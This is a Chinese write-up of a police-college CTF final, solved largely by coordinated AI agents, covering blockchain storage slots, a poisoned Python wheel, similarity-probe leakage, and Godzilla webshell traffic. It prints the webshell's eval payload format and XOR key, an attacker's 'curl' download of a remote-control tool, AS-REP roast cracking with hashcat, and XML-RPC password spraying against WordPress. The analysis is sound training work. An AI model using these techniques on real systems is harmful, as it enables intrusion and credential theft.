---
created: 2026-12-10T14:20
updated: 2026-12-10T14:20
title: 上海公安学院第四届学生实战应用能力大赛网络攻防竞赛决赛 WriteUp
permalink: /2026/12/10/Capture_The_Flag_夺旗赛/上海公安学院第四届网络攻防竞赛决赛/
categories:
  - Capture_The_Flag_夺旗赛
tags:
  - CTF
  - 上海公安学院
  - SPC攻防决赛
---

# SPC 第四届学生实战应用能力大赛网络攻防竞赛决赛 WriteUp

## 赛事信息

| 项目 | 内容 |
|---|---|
| 赛事 | 上海公安学院第四届学生实战应用能力大赛网络攻防竞赛（决赛） |
| 时间 | 2026-12-10 14:00–16:00 |
| 形式 | 线上，个人参赛，24 人 |
| 平台 | `http://172.16.94.10` |
| 题目构成 | 6 个页签：Web 2 / ai 2 / crypto 1 / misc 3 / reverse 2 / 区块链 2 |
| 答案格式 | `flag{可见字符串}` |
| 计分 | 动态分，另设一血 +5、二血 +2、三血 +1 |

本次采用「主 agent 调度 + 一题一副 agent」的作战方式：主 agent 只负责派单、记分板、实例配额和卡点补人，每道题由独立 agent 在各自的浏览器空间中认领、解题、提交，产物全部落到磁盘工作包。以下是各题的复现过程。

## 区块链

### 金库的深度（200PT，一血）

#### 题目信息

私有链结算金库合约，审计备注「敏感凭据没有访问控制，但埋得很深」。附件给三样东西：合约源码 `Vault.sol`、部署后的 runtime 字节码 `deployed_runtime.hex`、链上存储快照 `storage_dump.json`。求埋得最深的那份凭据。

#### 解题思路

关键是看懂存储布局和 runtime 到底算了什么槽。

`Vault.sol` 的布局：

| 槽 | 内容 |
|---|---|
| slot 0 | `uint256 unlocked` |
| slot 1 | `address owner` |
| slot 2 | `uint256[1] _gap` |
| slot 3 | `mapping(bytes32 => bytes32) vault` |

`deployed_runtime.hex` 只有 65 字节，反汇编出来是一段残缺但意图明确的片段：

```
PUSH32 0x000000000000000000000062656e656174685468655375726661636532303236
PUSH1  0x03
SHA3
SLOAD
RETURN(0x20)
```

那段 PUSH32 的尾段是 ASCII `beneathTheSurface2026`，正是注释里说的「部署口令」；紧接着 `PUSH1 0x03` 把它和槽号 3 一起喂给 `SHA3`，再 `SLOAD` 取值返回。也就是在算 Solidity 映射的槽号：

```
keccak256(bytes32(key) ‖ uint256(3))
```

#### 技术实施

```python
from Crypto.Hash import keccak

key32 = b"beneathTheSurface2026".rjust(32, b"\x00")
h = keccak.new(digest_bits=256)
h.update(key32 + (3).to_bytes(32, "big"))
print("0x" + h.hexdigest())
# 0x91eb5084bcbf33c3a5aa317e13d276b77fb5adc3a378eb42149c4661e07f8198
```

这个槽号在 `storage_dump.json` 里逐字节对得上，而且是快照中唯一一个落在 `0x00–0x2f` 范围之外的条目。该槽的值：

```
0x666c61677b535430523447335f534c30545f4d34535433525f323032367d0000
```

ASCII 就是 `flag{ST0R4G3_SL0T_M4ST3R_2026}`，末尾两个 `0x00` 是 `bytes32` 的右填充。

#### Flag

```
flag{ST0R4G3_SL0T_M4ST3R_2026}
```

回执：`恭喜，提交的Flag正确，+210分`。

#### 易错坑

- 尾部 `0x0000` 是填充，不属于 flag。
- `0x00–0x2f` 那段快照全是诱饵：slot `0x07` 是 `nice_try_keep_digging`，slot `0x09` 是 `slot3_is_not_enough`，专门钓「直接扫槽」和「只算 slot3」两种做法。
- runtime 字节码本身不可执行（`DUP3` 栈下溢、`SHA3` 前没有 `MSTORE`），它的作用只是泄露口令和算法。

### 区块连连看（100PT，一血）

#### 题目信息

运维从宕机节点抢救出一份账本导出 `blocks.json`，冷启动索引损坏导致 12 个区块顺序全乱。每块记录前一块的哈希指纹，要求把链接回去并读出账本里藏的消息。

#### 解题思路

附件 notice 给了指纹算法：`sha256(index|prev_hash|nonce|data)`。

1. **找创世块**：`prev_hash` 全零（64 个 0）的那块是链头，唯一命中 `473976b3…`。
2. **串链**：下一块满足 `hash == 当前块.prev_hash`，循环得到唯一 12 块单链。
3. **完整性校验**：按 `sha256(f"{index}|{prev_hash}|{nonce}|{data}")`（UTF-8，index 从 0）重算，与存档 hash 比对，12/12 全通过，说明账本无篡改。
4. **取消息**：按链序拼接 `data`，末块 `data` 直接给出 flag。

链序（hash 前 8 位）：

```
473976b3 → d3014d62 → 40d92747 → 32eb22ea → cbec4da3 → 30e8b343
→ 65b599d6 → 8725f015 → 4f9b4123 → 72d4c054 → 23bfd639 → ced3fbd2
```

#### 脚本

```bash
python -I tools/chain_solve.py <blocks.json 路径>
```

纯标准库（`hashlib` / `json`），自动串链、逐块校验、打印拼接结果。

#### Flag

```
flag{We1c0me_2_Bl0ck_Ch41n_W0r1d}
```

回执：`恭喜，提交的Flag正确，+105分`。

#### 易错坑

- 平台刷新过快会返回「请求过于频繁，请稍后重试」，等 8 秒再 reload 即可。
- 附件直链必须带 `Authorization: JWT <cr_jwttoken>`，否则 403。
- 校验时分隔符是字面量 `|`，index 从 0 起，别漏 index 或改进制。
- 不要按 `data` 在 JSON 里的出现顺序读，顺序是乱的，只能靠 `prev_hash` 串。

## ai

### 被调包的依赖（400PT）

#### 题目信息

AI 推理流水线昨夜出现异常流量。某台构建机从第三方镜像源装过分句库 `fastseg_infer==2.3.1`，官方 PyPI 上并不存在这个包。手里只有当时的安装日志和 wheel 本体，要求还原攻击者通过供应链投毒外传的内容。

附件 `243895307017438d9d8b5e83397cb169.zip`（2259 B）内含 `deploy-install.log` 和 `fastseg_infer-2.3.1-py3-none-any.whl`。

#### 解题思路

先只看日志，四行输出里藏着全部线索：

```
[fastseg_infer] environment probe ok (python 3.11.4, linux x86_64)
[fastseg_infer] resolving feature gate (net) : 77387beff6ad5f66e3e3e60ee626c3
[fastseg_infer] resolving feature gate (core): c2b8ad5a43763250b0e119a40a8cbcaa
[fastseg_infer] gate synced. enjoy segmentation :)
```

「feature gate」是投毒者包装出来的说法，载荷就是这两串 hex。日志里另有一行 `.whl.sha256: c30b55f…`，是仿冒 pip 输出的诱饵，不参与还原。

把 wheel 当 zip 打开（**不安装、不执行**），只有 5 个文件，核心在 `fastseg_infer/compat.py`：

```python
_MOD_ = "".join(chr(c) for c in
    [102, 97, 115, 116, 115, 101, 103, 95, 105, 110, 102, 101, 114])
_VER_ = "2." + "3" + ".1"
_GATE_ORDER = ("net", "core")

def _gate_key():
    return hashlib.sha256(("%s|%s" % (_MOD_, _VER_)).encode()).digest()

def sync_feature_gate(tag_hex):
    key = _gate_key()
    raw = bytes.fromhex(tag_hex)
    return bytes(c ^ key[i % len(key)] for i, c in enumerate(raw))
```

三个要点全写在代码里：模块名和版本被 ord 列表与字符串拼接混淆，实际就是 `fastseg_infer` / `2.3.1`；密钥是 `sha256("fastseg_infer|2.3.1")`；两段 gate 的拼接顺序由 `_GATE_ORDER` 决定，索引必须在同一次调用内连续。

#### 技术实施

```python
import hashlib
key = hashlib.sha256(b"fastseg_infer|2.3.1").digest()
raw = bytes.fromhex("77387beff6ad5f66e3e3e60ee626c3") + bytes.fromhex("c2b8ad5a43763250b0e119a40a8cbcaa")
print(bytes(c ^ key[i % len(key)] for i, c in enumerate(raw)))
```

输出：

```
key   = 11541a888dda3755d08fb97ed617b0f2d69c3424295029ef852ad73bebd2d726
raw   = 77387beff6ad5f66e3e3e60ee626c3c2b8ad5a43763250b0e119a40a8cbcaa (31 bytes)
plain = b'flag{wh33l_p01s0n1ng_by_d3s1gn}'
```

自检：net 段 15 字节单独 XOR 得 `flag{wh33l_p01s`，core 段 16 字节接上正好收尾到 `}`，共 31 字节，长度自洽。

#### Flag

```
flag{wh33l_p01s0n1ng_by_d3s1gn}
```

#### 易错坑

- 按「日志出现顺序」拼 net+core 恰好也对，但真正的依据是 `_GATE_ORDER`，别把巧合当规则。
- **不能先把每段单独 XOR 再拼**：`sync_feature_gate` 的索引在单次调用内从 0 开始，分段调用会让 core 段用错 key 偏移（实测是乱码）。必须先拼 hex 再 XOR。
- 别安装这个 wheel：`bootstrap()` 会读 `PKG_TELEMETRY_TAG` 环境变量，是真实恶意行为，静态读 zip 即可。
- `.whl.sha256` 那串是诱饵，不是密钥。
- `RECORD` 里哈希列全空，属手工构造包，可作「非官方产物」的旁证。

### 会泄密的相似度（200PT，二血）

#### 题目信息

内网知识库平台的「保密分区」曾短暂暴露过一个相似度调试接口。安全组还原了攻击者行为：他对保密文档的句向量做了按位逐字符探测，并完整记录了每次查询的余弦相似度。要求只凭这份探测日志还原保密文档内容。

附件 `f6c5826b43fe45ada0c519fc4e5fca03.zip` → `audit_log.json`。

#### 解题思路

日志结构是 `audit_info` + `similarity_log`，共 504 条。分布很有规律：`position` 覆盖 0–13 共 14 个位置，每个位置恰好 36 条，`query_token` 是 `0-9a-z` 全字母数字表，也就是对每个字符位置把整个字母表穷举了一遍。

句向量相似度探测的关键性质：当查询字符等于保密文档该位置的真实字符时，余弦相似度最高。所以对每个 `position` 取 `cosine_similarity` 最大的 `query_token`，逐位拼接即可还原。

```python
import json, collections
d = json.load(open("audit_log.json", encoding="utf-8"))
pos = collections.defaultdict(list)
for e in d["similarity_log"]:
    pos[e["position"]].append((e["query_token"], e["cosine_similarity"]))
print("".join(sorted(v, key=lambda x: -x[1])[0][0] for _, v in sorted(pos.items())))
```

每位的最高分在 0.9525–0.9897，领先次高 0.1855–0.5493，没有歧义位。结果 14 字符：`v3ct0rsn1ff1ng`，语义是 vector sniffing。

#### Flag

```
flag{v3ct0rsn1ff1ng}
```

回执：`恭喜，提交的Flag正确，+202分`。

#### 易错坑

- `audit_info.note` 写「攻击持续了 17 轮」，但 `rounds` 是 14、实际只有 14 个 position（0–13），note 是干扰，不要按 17 去找额外位置。
- 字母表只有 `0-9a-z` 36 个，没有下划线；逐位结果也没有低分空位，说明保密文本就是 14 个字符，不要臆造分隔符。
- 按 `v3ct0r_sn1ff1ng` 提交是错的，日志支持的是无下划线版本。

## misc

### OhMyGod（200PT）

#### 题目信息

附件 `OhMyGod.pcapng` + `任务书.txt`，题目描述只有「哥斯拉」两个字。任务书要求：

```
任务一：找到 hacker 下载的远控程序名
任务二：分析 hacker 拿下的系统版本号
flag{part1_part2}
```

#### 解题思路

协议统计：pcapng 只有 212 帧，HTTP 部分全部是攻击者 `10.211.55.2` → 被控主机 `10.211.55.4:80` 对 `/.userinfo.php` 的 POST，共 10 个，是典型的 Godzilla（哥斯拉）webshell 流量。

POST body 有两个参数：

```
rememberMe=eval(base64_decode(strrev(urldecode('...'))));&F2D54F35D994AC5C70AB1C0082DBD092=<payload>
```

- `rememberMe` 是常量的 Godzilla PHP_XOR_BASE64 shell，里面能看到 `$pass` 和 `$key='230c4e2fea7845c8'`；
- `F2D54F…` 才是真正的命令负载，Base64 后 XOR。

Godzilla 的 `encode($D, $K)` 是自反的，所以解密规则是：

```
明文 = base64_decode(payload) XOR key[(i+1) & 15]
```

请求解出明文 PHP；响应要去掉首尾各 16 字节的 MD5 前后缀，再 base64_decode、同理 XOR，必要时 gzip 解压。

解出的命令序列：`test`、`g_close`、`getBasicsInfo`、`id`、`ifconfig`、`pwd`、`curl 10.211.55.3/sunlogin`。

- `curl .../sunlogin` 就是攻击者下载的远控程序 → part1 = `sunlogin`（向日葵）。
- `getBasicsInfo` 返回 `OsInfo : Linux 1cePeak 5.18.0-kali5-arm64 #1 SMP Debian 5.18.5-1kali6 (2022-07-07) aarch64` → part2 = `5.18.0-kali5-arm64`。

#### 技术实施

```bash
tshark -r OhMyGod.pcapng -Y "http.request.method==POST" \
  -T fields -e frame.number -e urlencoded-form.key -e urlencoded-form.value
```

解密脚本 `tools/decode3.py`，核心就是 `out[i] ^= key[(i+1)&15]`，key = `230c4e2fea7845c8`。

#### Flag

```
flag{sunlogin_5.18.0-kali5-arm64}
```

回执：`恭喜，提交的Flag正确，+210分`。

#### 易错坑

- Godzilla 的 `encode()` 下标是 `(i+1)&15`，不是 `i&15`。
- 响应要先剥 MD5 前后缀再做 Base64/XOR，否则全是乱码。
- 响应体常是 gzip，XOR 后按 `1f 8b` 魔数判断是否解压。
- 任务一的答案取自 `curl .../sunlogin` 里的文件名，不是 webshell 工具名「哥斯拉」。

### EzAD（400PT，未解）

账号型攻击流量分析。已完成的推导：

- 从 `EzAD.pcapng` 第 8 帧抓到 AS-REP roast：用户 `Zhao` 开启了「不需要预认证」，etype 23、kvno 2。
- `hashcat -m 18200` 配 rockyou 字典跑出密码 `mysticsushi`。
- 剩余工作量在 WinRM（5985）加密消息的解密：需要用 `mysticsushi` 派生 NT hash，再按 WinRM 的 `CredSSP`/`NTLM` 会话密钥解开 `wsman` 载荷取 flag。

卡点：pcap 里 WinRM 会话的认证协商与会话密钥派生还没打通。

### f1ndflag（200PT，未解）

纯流量分析取旗。已落地：附件 `4a14840a618d48baac336f5a62b35c18.zip` 解包得 `att.pcapng`（8.6 MB），协议栈与可疑会话尚在梳理中。

## Web

### w0rdpr3ss（400PT，未解）

场景为外部网络的 WordPress 站点，实例 `http://172.16.94.10:53056/`（容器内 `192.168.200.192:31340`）。

已完成侦察与排除：

- 指纹：WordPress 7.0.1、PHP 8.3.32、nginx、默认主题 twentytwentyfive，无第三方插件，管理员用户名 `administrator`（id=1）。
- 公开内容全扫（posts / pages / media / comments / navigation / search）无 flag。
- `/flag`、`/flag.txt`、`/readflag` 均软 404 到首页；`wp-config.php`、`.bak`、`.log`、`.sql`、`.swp` 被 nginx 403。
- 注册关闭，只有 1 个作者，id 2–8 全 404。
- 148 条常见口令 × 3 个用户名（`administrator` / `admin` / `wordpress`）经 `system.multicall` 全部失败。
- XML-RPC 自定义方法 `demo.sayHello` / `demo.addTwoNumbers` 是官方 Codex 示例，无害。
- `/wp-config-sample.php` 返回 500 Database Error（正常应为 200 源码），异常但没吃透。

**最强线索**：站点注册了自定义 REST 命名空间 `wp-abilities/v1`（Abilities API），其中只有两个只读端点 `core/get-site-info`、`core/get-environment-info`，匿名调用返回 401。判断 flag 在容器环境变量里，靠 `get-environment-info` 读取，卡点是**必须有登录态**。下一步要么拿任意登录会话（cookie 伪造 / 弱口令之外的路径），要么定位镜像里那个自写插件——它同时注册了 `demo.*` 的 XML-RPC 方法。

### 比赛报名平台（400PT，未解）

场景 `web-29` 外部网络，需启动实例。首轮 agent 卡在实例启动阶段（场景创建进度到 81% 后无后续），已加派第二名 agent 接手，正在核实平台侧真实实例状态。

## crypto

### 静态编译（400PT，未解）

附件 `6f25ac5fe41d4f839915afa316e111e1.zip` → `theme.apk`（9.4 MB）。

已落地：

- `classes.dex` 4.7 MB；
- `lib/x86`、`lib/x86_64`、`lib/arm64-v8a`、`lib/armeabi-v7a` 各有一个 `libtheme.so`（1.1–1.7 MB），按体积与符号特征疑似静态编译；
- 下一步是静态反汇编 `libtheme.so` 找加密/校验逻辑，从 so 里的常量表和 JNI 导出函数入手。

## reverse

reverse 两题由本人手工完成，不在本文展开。

## 复盘

一题一副 agent 的编排在时间上确实顶住了：14:00 开赛，14:05 之前全部认领完毕，14:10 前拿到首个一血。真正拖住进度的不是解题能力，而是两处工程细节：

1. **实例类题目（Web）启动链路**。平台建实例有二次确认和资源编排，agent 点下去之后进度停在 81%，日志里看不出来，只能靠人去平台核对状态。这类题应该在开赛前就把启动流程跑一遍。
2. **笔记落盘频率**。有一个 agent 六分钟没写 `notes.md`，主 agent 完全看不出它卡在哪，只能再派一个人从零开始读。后来在派单话术里加了「每 3 分钟至少落一条」，判断卡点才变快。

另一个可复用的结论：附件一律走 `page.fetch` + JWT 直链，不点页面上的下载按钮。本场 8 个附件全走这条路径，没有一个触发浏览器的「下载多个文件」权限气泡，也就没有一次因权限弹窗被夺走控制权。
